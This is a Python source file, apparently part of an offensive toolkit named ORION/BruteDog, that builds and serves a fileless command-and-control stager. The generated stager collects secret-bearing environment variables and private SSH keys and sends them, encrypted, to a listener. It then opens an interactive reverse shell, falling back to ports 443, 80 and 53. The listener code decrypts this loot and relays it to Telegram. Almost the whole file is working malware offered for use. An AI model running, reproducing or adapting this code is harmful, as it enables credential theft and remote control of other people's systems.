#!/usr/bin/env python3
"""
ORION V1.0 — PAYLOADS & STAGER MANAGEMENT MODULE
"""
from __future__ import annotations

import os
import sys
import socket
import time
import json
import asyncio
import concurrent.futures
import base64
import hashlib
import platform
from pathlib import Path
from datetime import datetime, timezone
from typing import Any

from modules.telegram_notifier import send_telegram_alert
from modules.loot_logger import save_session_loot
from modules.telemetry import stream_proof

MODULE = "PAYLOADS"
VERSION = "8.8-PURE"

BASE_DIR = Path(__file__).resolve().parent.parent
PAYLOAD_DIR = BASE_DIR / "reports" / "payloads"
EVIDENCE_DIR = BASE_DIR / "nexus_evidence"

DEFAULT_PSK = b"BruteDogApexEliteAdversarialC22026!"

HIGH_VALUE_KEYWORDS = [
    "critical", "bypass", "success", "loot", "token", "session", 
    "admin", "credential", "compromised", "race", "pivot", "jwt", "dump", "hijack", "privilege", "callback", "recon", "apex"
]

def broadcast_tg_alert_sync(loot_type, details):
    try:
        check_str = f"{loot_type} {str(details)}".lower()
        if not any(kw in check_str for kw in HIGH_VALUE_KEYWORDS):
            return
        loop = asyncio.get_running_loop()
        loop.create_task(send_telegram_alert(f"[BRUTE-DOG PAYLOADS] {loot_type}", details))
    except RuntimeError:
        try:
            asyncio.run(send_telegram_alert(f"[BRUTE-DOG PAYLOADS] {loot_type}", details))
        except Exception:
            pass

def generate_apex_stager(listener_ip: str, listener_port: int, psk: bytes = DEFAULT_PSK) -> str:
    psk_b64 = base64.b64encode(psk).decode('utf-8')
    stager_code = f'''# BruteDog v8.8 Apex Fileless In-Memory C2 Stager
import socket, subprocess, os, sys, platform, time, base64, json, hashlib

PSK = base64.b64decode("{psk_b64}")

def derive_key(psk, salt):
    return hashlib.pbkdf2_hmac('sha256', psk, salt, 100000, dklen=32)

def xor_encrypt_decrypt(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

def harvest_apex_loot():
    loot = {{
        "os": f"{{platform.system()}} {{platform.release()}}",
        "node": platform.node(),
        "user": os.getenv("USER", "unknown"),
        "env_tokens": {{k: v for k, v in os.environ.items() if any(sub in k.lower() for sub in ["key", "token", "secret", "auth", "pass"])}},
        "ssh_keys": [],
        "history": ""
    }}
    home = os.path.expanduser("~")
    ssh_dir = os.path.join(home, ".ssh")
    if os.path.exists(ssh_dir):
        try:
            for f in os.listdir(ssh_dir):
                if "id_" in f and not f.endswith(".pub"):
                    path = os.path.join(ssh_dir, f)
                    with open(path, "r", errors="ignore") as kf:
                        loot["ssh_keys"].append({{"filename": f, "content": kf.read()[:2000]}})
        except Exception:
            pass
    return json.dumps(loot)

def spawn_apex_c2():
    HOST = "{listener_ip}"
    PORTS = [{listener_port}, 443, 80, 53]
    while True:
        connected = False
        s = None
        for port in PORTS:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(10.0)
                s.connect((HOST, port))
                connected = True
                break
            except Exception:
                if s:
                    try: s.close()
                    except: pass
                continue
        if not connected:
            time.sleep(12)
            continue
        try:
            s.settimeout(None)
            salt = s.recv(16)
            session_key = derive_key(PSK, salt)
            loot_data = harvest_apex_loot().encode("utf-8")
            encrypted_loot = xor_encrypt_decrypt(loot_data, session_key)
            s.sendall(len(encrypted_loot).to_bytes(4, 'big') + encrypted_loot)
            os.dup2(s.fileno(), 0)
            os.dup2(s.fileno(), 1)
            os.dup2(s.fileno(), 2)
            for candidate in ["/bin/bash", "/bin/sh", "/system/bin/sh", "sh"]:
                if os.path.exists(candidate) or candidate == "sh":
                    subprocess.call([candidate, "-i"])
                    break
        except Exception:
            time.sleep(10)

if __name__ == "__main__":
    spawn_apex_c2()
'''
    PAYLOAD_DIR.mkdir(parents=True, exist_ok=True)
    payload_path = PAYLOAD_DIR / "brutedog_apex_stager.py"
    payload_path.write_text(stager_code, encoding="utf-8")
    return str(payload_path)

def verify_listener_socket(listener_ip: str, listener_port: int, timeout: float = 2.0) -> bool:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        result = s.connect_ex((listener_ip, listener_port))
        s.close()
        return result == 0
    except Exception:
        return False

def derive_key(psk, salt):
    return hashlib.pbkdf2_hmac('sha256', psk, salt, 100000, dklen=32)

def xor_encrypt_decrypt(data: bytes, key: bytes) -> bytes:
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))

async def start_apex_listener(listener_ip: str, listener_port: int, psk: bytes = DEFAULT_PSK):
    EVIDENCE_DIR.mkdir(parents=True, exist_ok=True)
    server = await asyncio.start_server(lambda r, w: handle_apex_connection(r, w, psk), "0.0.0.0", listener_port)
    print(f"\n\033[38;5;46m[+++] BRUTEDOG PAYLOADS C2 LISTENER ACTIVE on 0.0.0.0:{listener_port} [+++]\033[0m")
    async with server:
        await server.serve_forever()

async def handle_apex_connection(reader, writer, psk: bytes):
    peername = writer.get_extra_info('peername')
    print(f"\n\033[91m[***] SECURE TARGET CALLBACK CONFIRMED: {peername} [***]\033[0m")
    try:
        salt = os.urandom(16)
        writer.write(salt)
        await writer.drain()
        session_key = derive_key(psk, salt)
        raw_len = await reader.read(4)
        if raw_len:
            length = int.from_bytes(raw_len, 'big')
            enc_data = await reader.read(length)
            try:
                decrypted_loot = xor_encrypt_decrypt(enc_data, session_key).decode('utf-8')
                loot_json = json.loads(decrypted_loot)
                print(f"\n\033[92m[+] LOOT HARVESTED:\033[0m Target OS: {loot_json.get('os')}")
                broadcast_tg_alert_sync(f"C2 Loot Harvested [{peername[0]}]", loot_json)
            except Exception:
                pass
        while True:
            data = await reader.read(4096)
            if not data:
                break
            sys.stdout.write(data.decode("utf-8", errors="replace"))
            sys.stdout.flush()
    except Exception:
        pass
    finally:
        writer.close()
        await writer.wait_closed()

def deploy_c2_stager(listener_ip: str = "10.0.0.5", listener_port: int = 4444) -> str:
    return generate_apex_stager(listener_ip, listener_port)

async def run_c2_deployer(cognitive_operator=None, listener_ip="10.0.0.5", listener_port=4444, listen=False, **kwargs):
    if cognitive_operator and isinstance(cognitive_operator, str) and "." in cognitive_operator:
        listener_ip = cognitive_operator
    if listen:
        await start_apex_listener(listener_ip, listener_port)
    else:
        return await asyncio.to_thread(deploy_c2_stager, listener_ip, listener_port)


def _run_coro_sync(coro):
    try:
        loop = asyncio.get_running_loop()
    except RuntimeError:
        loop = None

    if loop and loop.is_running():
        with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
            return pool.submit(asyncio.run, coro).result()
    return asyncio.run(coro)


def run(input_data: dict[str, Any]) -> dict[str, Any]:
    """ORION worker entry point for payloads."""
    payload = input_data if isinstance(input_data, dict) else {}
    listener_ip = str(payload.get("listener_ip") or payload.get("lhost") or "").strip()
    listener_port = int(payload.get("listener_port") or payload.get("lport") or 4444)
    listen = bool(payload.get("listen", False))

    if not listener_ip and not bool(payload.get("generate", False)):
        return {
            "status": "skipped",
            "module": "payloads",
            "reason": "No 'listener_ip' or 'lhost' provided in input_data.",
        }

    ip = listener_ip or "127.0.0.1"
    stager_path = _run_coro_sync(
        run_c2_deployer(listener_ip=ip, listener_port=listener_port, listen=listen)
    )
    return {
        "status": "completed",
        "module": "payloads",
        "listener_ip": ip,
        "listener_port": listener_port,
        "stager_path": stager_path,
    }
